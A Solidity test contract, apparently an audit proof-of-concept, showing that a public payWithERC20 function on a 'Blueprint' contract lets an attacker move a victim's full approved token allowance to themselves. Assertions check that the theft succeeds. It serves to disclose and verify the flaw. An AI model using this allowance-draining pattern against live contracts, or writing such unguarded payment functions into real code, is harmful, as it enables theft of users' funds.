// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Admin configures payment token and createAgent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves Blueprint for 1000 tokens (normal setup for agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker calls public payWithERC20 to drain victim's allowance
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
